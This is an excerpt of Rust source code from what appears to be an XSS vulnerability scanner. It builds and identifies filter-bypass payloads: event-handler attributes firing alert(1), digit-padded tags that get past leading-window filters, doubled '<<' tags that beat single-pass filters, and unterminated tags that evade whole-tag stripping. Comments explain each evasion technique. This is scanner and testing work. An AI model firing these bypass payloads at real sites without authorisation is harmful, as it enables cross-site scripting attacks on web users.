        "style=content-visibility:auto oncontentvisibilityautostatechange=alert(1) class={CLASS}",
        "onmouseover=alert(1) class={CLASS}",
        "onmouseover=\"alert`1`\" id=\"{ID}\"",
    ]
    .iter()
    .map(|attrs| crate::scanning::markers::fill_markers(&format!("{lead}<{tag} {attrs}>x")))
    .collect()
}

/// Leading-window ("positional") filter bypass payloads.
///
/// Some server-side filters entity-encode or strip only a fixed *leading window*
/// of the reflected value (e.g. "the first 20 characters are entity-encoded, the
/// rest is raw" or "alphabetic characters in the first 10 are hex-encoded").
/// Active probing places its per-character probe near the start of the value, so
/// such a filter makes the tag-forming characters (`<` / `>`) look
/// unconditionally blocked in `invalid_specials` when they are in fact usable
/// past the window. Both [`synthesize_payloads`] and the broad catalog then obey
/// that (mis)classification and drop every tag payload, so the reflection is
/// missed entirely even though it is exploitable.
///
/// This emits a small, fixed set of *padded* tag payloads: a run of inert digits
/// (see [`POSITIONAL_PAD_LENGTHS`]) followed by a self-firing tag carrying the
/// class marker, so the real vector lands past the leading window. It is only
/// meaningful for an HTML-text reflection, which needs a tag injection — an
/// attribute-context reflection already breaks out angle-free and gains nothing.
///
/// Emitted for **every** HTML-text reflection, not gated on `invalid_specials`,
/// because a leading-window filter is invisible to the per-character probe: the
/// probe places its `<` past the window, so it reflects raw and `<` is recorded
/// *valid* — yet the real payload puts `<` at offset 0, inside the window, where
/// it is encoded. There is thus no filter-profile signal to gate on. The cost is
/// nil on an easily-exploitable parameter: the ordinary tag payloads run first
/// (see the caller's ordering) and the DOM phase stops at the first `[V]`, so
/// these padded variants are only ever *sent* when the plain tags all failed —
/// exactly the positional-filter case they exist for.
///
/// FP-safe by the same DOM-marker verification as everything else: if there is
/// no positional window (an unfiltered param already verified above, or a proper
/// filter encodes `<` everywhere), the padded `<` is either redundant or still
/// encoded, so the marker element never materializes and nothing promotes to
/// `[V]`; the encoded echo is inert and adds no `[R]` either.
///
/// These payloads deliberately carry raw `<` / `>` even when those characters
/// are in `invalid_specials`, so the caller's raw-angle prune must exempt them
/// via [`is_positional_pad_bypass`].
pub(crate) fn positional_pad_payloads(context: &InjectionContext) -> Vec<String> {
    // Only HTML-text reflections need a tag injection; attribute/JS/CSS contexts
    // break out without `<`, so a positional angle filter never blocks them.
    if !matches!(context, InjectionContext::Html(_)) {
        return Vec::new();
    }
    let class = crate::scanning::markers::class_marker();
    let mut out = Vec::with_capacity(POSITIONAL_PAD_LENGTHS.len() * POSITIONAL_PAD_SHAPES.len());
    for &pad_len in POSITIONAL_PAD_LENGTHS {
        let pad = "0".repeat(pad_len);
        for shape in POSITIONAL_PAD_SHAPES {
            out.push(format!("{pad}{}", shape.replace("{CLASS}", class)));
        }
    }
    out
}

/// Whether `payload` is a [`positional_pad_payloads`] leading-window bypass: it
/// begins with a run of at least [`POSITIONAL_PAD_MIN_RUN`] ASCII digits
/// immediately followed by a `<`. The raw-angle prune (which drops any payload
/// carrying a `<`/`>` the filter reports blocked) must keep these — their whole
/// premise is that the block is positional, so the raw `<` *can* pass once the
/// pad pushes it past the window.
pub(crate) fn is_positional_pad_bypass(payload: &str) -> bool {
    let digits = payload.bytes().take_while(u8::is_ascii_digit).count();
    digits >= POSITIONAL_PAD_MIN_RUN && payload.as_bytes().get(digits) == Some(&b'<')
}

/// Doubled-angle ("sub-not-gsub") filter bypass payloads.
///
/// A common filter class strips or entity-encodes only the *first* `<` (and
/// sometimes the first `>`) — a `str::replace`/`sub` that fires once instead of
/// globally. Active probing sends a lone `<`, sees it removed, and records `<`
/// in `invalid_specials`, so [`synthesize_payloads`] and the broad catalog then
/// drop every tag payload and the reflection is missed even though it is
/// trivially exploitable: doubling the angle (`<<svg …>>`) lets the surviving
/// second `<` open a real tag once the filter has spent its single pass on the
/// first one.
///
/// Emitted for **every** HTML-text reflection, not gated on `invalid_specials`,
/// for the same reason as [`positional_pad_payloads`]: a per-character probe
/// cannot tell a global `<` strip (these payloads stay inert) from a first-only
/// one (they fire), so there is no reliable profile signal to gate on. The cost
/// is nil on an easily-exploitable parameter — the ordinary tag payloads run
/// first and the DOM phase stops at the first `[V]`, so the doubled variants are
/// only ever *sent* when every plain tag was angle-filtered, exactly the
/// sub-filter case they exist for.
///
/// FP-safe by the same DOM-marker + sink co-survival verification as everything
/// else: against a *global* `<` strip (or an entity-encode-everything filter)
/// the doubled `<<` collapses to inert text, no tag element materializes, and
/// nothing promotes to `[V]` — nor to `[R]`, since the reflected bytes carry no
/// executable position. Only a genuine first-only filter yields a parsed tag
/// carrying the marker class and a live handler.
///
/// Carries raw `<` / `>` deliberately, so the caller's raw-angle prune must
/// exempt it via [`is_sub_filter_doubled_bypass`].
pub(crate) fn sub_filter_doubled_payloads(context: &InjectionContext) -> Vec<String> {
    // Only HTML-text reflections need a tag injection; attribute / JS / CSS
    // contexts break out without `<`, so a sub-filter on angles never blocks
    // them.
    if !matches!(context, InjectionContext::Html(_)) {
        return Vec::new();
    }
    let class = crate::scanning::markers::class_marker();
    SUB_FILTER_DOUBLED_SHAPES
        .iter()
        .map(|shape| shape.replace("{CLASS}", class))
        .collect()
}

/// Whether `payload` is a [`sub_filter_doubled_payloads`] doubled-angle bypass:
/// it opens with `<<`. The raw-angle prune (which drops any payload carrying a
/// `<`/`>` the filter reports blocked) must keep these — their whole premise is
/// that the block is a single pass, so the second raw `<` *can* open a tag once
/// the first is consumed. No catalog payload begins with `<<`, so the prefix
/// cleanly identifies the shape without a sentinel shared across modules.
pub(crate) fn is_sub_filter_doubled_bypass(payload: &str) -> bool {
    payload.starts_with("<<")
}

/// Payloads for a filter that removes whole tags ([`TAG_FILTER_SHAPES`]).
///
/// The bulk probe cannot tell such a filter from a character filter: its lone
/// `<>` is a complete tag to `<[^>]*>`, so `<` and `>` read as blocked although
/// an unterminated tag passes. So these go into both catalogs whatever the probe
/// said, and the raw-angle prune keeps them via [`is_tag_filter_bypass`].
///
/// They sit right behind the plain shapes: an unfiltered parameter verifies
/// before them, and an escaping one spends its early-exit budget on them instead
/// of on later payloads. A filter that also removes unterminated tags, or the
/// attributes, leaves no marker element to verify.
pub(crate) fn tag_filter_payloads(context: &InjectionContext) -> Vec<String> {
    let InjectionContext::Html(delim) = context else {
        return Vec::new();
    };
    let lead = match delim {
        Some(DelimiterType::Comment) => "-->",
        _ => "",
    };
    TAG_FILTER_SHAPES
        .iter()
        .map(|shape| format!("{lead}{}", crate::scanning::markers::fill_markers(shape)))
        .collect()
}

/// Whether `payload` is one of [`tag_filter_payloads`]. Compared up to the
/// handler call, which `--custom-alert-value` rewrites.
pub(crate) fn is_tag_filter_bypass(payload: &str) -> bool {
    static LEADS: std::sync::LazyLock<Vec<String>> = std::sync::LazyLock::new(|| {
        TAG_FILTER_SHAPES
            .iter()
            .filter_map(|shape| shape.split_once("alert("))
            .map(|(lead, _)| crate::scanning::markers::fill_markers(lead))
            .collect()
    });
    let payload = payload.strip_prefix("-->").unwrap_or(payload);
    LEADS.iter().any(|lead| payload.starts_with(lead.as_str()))
}

#[cfg(test)]
mod tests;
